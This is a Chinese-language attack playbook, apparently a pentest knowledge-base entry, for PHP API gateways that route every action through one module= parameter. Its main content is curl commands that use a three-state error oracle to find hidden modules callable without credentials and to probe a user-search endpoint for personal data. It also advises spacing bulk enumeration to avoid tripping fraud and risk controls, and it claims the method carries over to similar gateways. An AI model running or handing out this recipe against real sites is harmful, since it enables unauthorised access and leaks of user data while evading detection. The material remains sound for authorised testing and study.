# PHP module 路由网关：隐藏模块零凭据可达 + 三态 oracle 判定

## 0. 适用面与前置条件

- 目标后端为**自研 PHP 网关**：所有业务动作收敛到一个入口 `POST /api/v1/index.php`，靠 `application/x-www-form-urlencoded` 的 `module=` 参数分发（形如 `/users/getCredit`、`/merchants/getPublicInfo`）。
- 响应统一包裹：`{"status":"SUCCESS|ERROR","data":...,"timestamp":"...","runTime":N}` —— 这是该类网关的可靠指纹。
- 零账号、零 Cookie、零 token 即可测试；只需能 HTTPS 到达目标（SNI = 站点域名；源站 IP 直连时用 `--resolve` 或直接以 IP 为 Host）。
- **不要走本地 HTTP 代理/中间盒**，会改写响应造成假阴性；一律 `curl --noproxy '*'`。
- 需要一个可用的 merchantId：从 SPA bundle、首页内联 CONFIG 或 `module=/merchants/getPublicInfo` 取。

## 1. 先校准三态（判定的核心，必做）

```bash
T=https://<TARGET>; MID=<MERCHANT_ID>
# ① 阴性基线：随机不存在的 module
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/zzqxNope/zzqxNope&merchantId=$MID"
# 期望 200 / 约 108B：{"status":"ERROR","data":{"message":"Invalid Action!"}} → 路由未注册

# ② 受保护基线：已知需要登录的模块（不带 accessId/accessToken）
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/getCredit&merchantId=$MID"
# 期望 200 / 约 109B：{"status":"ERROR","data":{"message":"Invalid Access!"}} → 路由已注册但鉴权拦截
```

三态互斥：

| 回执 | 含义 |
|---|---|
| `Invalid Action!` | module 未注册（路由不存在） |
| `Invalid Access!` | module 已注册，鉴权拦截 |
| `status=SUCCESS` + 业务 data | module 已注册且**未做鉴权校验** |

**必须先打这两条基线**，否则无法区分「业务兜底回执」与「真实放行」。

## 2. 测试目标模块

```bash
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/user/searchUser&merchantId=$MID"
# 命中：200 {"status":"SUCCESS","data":null,"timestamp":"...","runTime":30}
```

## 3. 参数探测

逐一试业务常见字段（直接拼进 form body）：

```bash
for p in "name=zzqxNoSuchUser" "mobile=99999999999" "userId=1" "keyword=zzqx"; do
  curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "module=/user/searchUser&merchantId=$MID&$p"
  echo
done
```

本实例四种参数均返回 `SUCCESS + data=null`（未命中用户）。

> 注意：**`SUCCESS + data=null` 不等于接口无效**，只说明这次查询没命中。换 merchantId、换字段名、换真实值域（前缀/后缀/完整手机号）继续试；可达性已由 `SUCCESS` 本身证明，不能据此否定漏洞。

## 4. 边界确认（防止把单点当整族）

同网关同期对照：

- `module=/user/transfer` → `Invalid Action!` —— 单数 `user` 控制器并非整体免鉴权，只是该方法不存在；
- `module=/transaction/insert` → `Invalid Access!` —— 同族新控制器里确实有受保护动作。

结论：必须**逐 action 验证**；`/user/searchUser` 的放行是该 action 的鉴权缺口，不可外推到整个控制器或整站。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回 HTML / 404 / SPA 外壳 | 打到了前端 hash 路由（`#deposit` 等不会上服务器）；必须打 `/api/v1/index.php` |
| `status=ERROR` 参数错误 | 用了 JSON body；改 `application/x-www-form-urlencoded` |
| 所有模块都 `Invalid Action!` | module 名拼错 / 大小写 / 缺前导斜杠；从 SPA bundle 的 API 清单取准确路径 |
| 所有模块都 `Invalid Access!` | 该 action 需要 accessId/accessToken；确认空串是否触发 fail-open（同网关另一族见 kb#1324） |
| 响应被改写、体积异常 | 走了本地代理；`--noproxy '*'` 直连，必要时 `--resolve <domain>:443:<IP>` |
| `data=null` | 查询参数没命中；换 merchantId / 字段名 / 值域，不代表漏洞不成立 |

## 6. 自动化建议

从 SPA 主 bundle 提取 module 清单（形如 `/xxx/yyy` 的字符串常量），去重后逐个 POST；每批夹带两条基线（随机 + 受保护）做校准。串行 ≥2s，避免触发风控。

## 7. 影响与边界

- 已证：隐藏模块 `/user/searchUser` 无需任何凭据即可调用（`status=SUCCESS`）。
- 本轮参数未命中用户（`data=null`），未取得数据，故定级 **medium**；若后续换参数命中，则为用户查询接口的数据泄露，可直接上调。
- 该三态 oracle 也适用于同型网关的其它 module：可先用它判断「模块是否存在」与「是否存在鉴权门」，再决定投入方向。